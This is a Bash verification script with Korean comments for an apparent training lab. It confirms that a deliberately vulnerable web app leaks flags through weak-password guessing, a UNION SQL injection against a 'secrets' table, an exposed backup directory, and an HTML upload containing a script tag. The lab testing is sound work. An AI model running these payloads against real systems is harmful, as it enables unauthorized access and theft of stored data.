#!/bin/bash
# attacker VM에서 target 웹앱을 상대로 취약점 5개를 확인한다.
# 사용법: ./verify.sh  (대상 기본값 10.10.10.10)
# 두 모드 비교: target에서 sudo bq-mode vuln|safe 로 바꾼 뒤 각각 실행.
T="http://${1:-10.10.10.10}"
JAR=$(mktemp)
JAR2=$(mktemp)
flag() { grep -o 'FLAG{[^}]*}' || echo '(없음)'; }

echo "=== 대상: $T ==="

echo "=== V1 약한 로그인 (틀린 비번 반복 -> 약한 비번) ==="
for pw in 123456 password qwerty admin letmein sunshine; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -c "$JAR" -b "$JAR" -d "username=admin&password=$pw" "$T/login")
  echo "  admin/$pw -> $code"
done
echo -n "  /admin 플래그: "; curl -s -b "$JAR" "$T/admin" | flag

echo "=== V2 SQL 인젝션 (검색창 UNION) ==="
curl -s -c "$JAR2" -b "$JAR2" -d "username=admin&password=sunshine" "$T/login" >/dev/null
echo -n "  secrets 플래그: "
curl -s -b "$JAR2" -G "$T/board" --data-urlencode "q=zzz' UNION SELECT id,value,'x','x' FROM secrets --" | flag

echo "=== V4 디렉터리 노출 ==="
echo -n "  /files/ 에 backup 보임: "; curl -s -b "$JAR2" "$T/files/" | grep -o 'backup' | head -1 || echo '(없음)'
echo -n "  백업 파일 플래그: "; curl -s -b "$JAR2" "$T/files/backup/db_backup_old.txt" | flag

echo "=== V5 파일 업로드 (.html) ==="
echo '<script>alert(1)</script>' > /tmp/evil.html
echo -n "  업로드 응답 플래그: "
curl -s -b "$JAR2" -F "title=up" -F "body=" -F "attachment=@/tmp/evil.html" "$T/board/new" | flag
echo -n "  evil.html Content-Type: "; curl -s -I -b "$JAR2" "$T/files/evil.html" | grep -i '^content-type' || echo '(404)'

rm -f "$JAR" "$JAR2" /tmp/evil.html
echo "=== 끝 (V3 저장형 XSS는 랩 호스트 브라우저로 따로 확인) ==="
